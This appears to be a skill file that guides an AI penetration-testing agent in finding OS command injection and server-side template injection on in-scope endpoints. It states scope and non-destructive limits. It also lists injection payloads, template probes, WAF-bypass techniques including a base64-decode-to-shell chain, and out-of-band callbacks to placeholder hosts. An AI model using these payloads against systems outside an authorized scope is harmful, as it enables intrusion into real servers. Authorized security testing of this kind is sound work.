---
name: command-injection
description: Find OS command injection and server-side template injection (SSTI) on in-scope endpoints — detect via time-based or OOB callbacks, exploit with WAF-safe payloads (newline, encoding, base64), never destructive. Use when the task mentions "command injection", "RCE", "OS injection", "SSTI", "template injection", "ping/host parameter".
---

# command-injection

Command injection turns a parameter into shell: classic sinks are ping/host/diagnostic fields, file paths, image processors, export features. Detection is blind-first: `sleep 10` / `ping -c` time delays, or OOB DNS/HTTP callbacks (Collaborator) — they work even when output is suppressed. Exploitation must stay non-destructive: read-only proof (`id`, `whoami`, file read) is enough; no reverse shells on production, no data destruction. SSTI is the same bug one layer up (template engines: `{{7*7}}` → `49`): detect with polyglot probes, escalate only to read/env disclosure. WAFs block `;`, `|`, backticks — use newline `%0a`, `&&` variants, encoding, base64-decode chains.

## Scope guard

Load `scope.json` via `scope-guard`; in-scope hosts only, within rate limits. Non-destructive proof only (safe harbor): no persistence, no reverse shells, no data exfiltration beyond proof. Time-based probes: 5-10s max, few attempts.

## Run

1. Inputs: params/endpoints from enumeration; prioritize `host, ip, ping, domain, file, path, cmd, exec, lang, template, url, filename, type, charset`.
2. Detection: per param inject `; sleep 5`, `| sleep 5`, `$(sleep 5)`, backtick variant, and `%0asleep 5`; measure response time vs baseline. OOB: `; nslookup <id>.oob.example` / `curl http://<collab>/<id>`.
3. If time/OOB confirms → identify shell and OS (errors, `; uname -a` via OOB or output if reflected).
4. Reflected output? Try direct output exfil (`; id`) — fastest proof.
5. SSTI probe: `${7*7}`, `{{7*7}}`, `<%=7*7%>`, `{7*7}` — a computed number in response = SSTI; escalate to `{{config}}`, env read depending on engine (Jinja2/Twig/Freemarker payloads).
6. WAF bypass: newline instead of `;`, double-URL-encoding, base64 (`echo <b64> | base64 -d | sh` needs a pipe-free variant), comment truncation.
7. Rank **Leads** (endpoint, param, sink type, proof) in report + JSON.

## Outputs

Under `outputs/vulns/<D>/`: `cmdi-candidates.txt`, `cmdi-leads.json` (`[{ "endpoint", "param", "sink": "os|ssti", "detection": "time|oob|reflected", "proof", "severity_hint" }]`), `command-injection.md` (with Leads); append to `notes/`.

**Feeds**: confirmed leads → `04-reporting/triage-findings`. Details: `reference.md`; examples: `examples.md`.
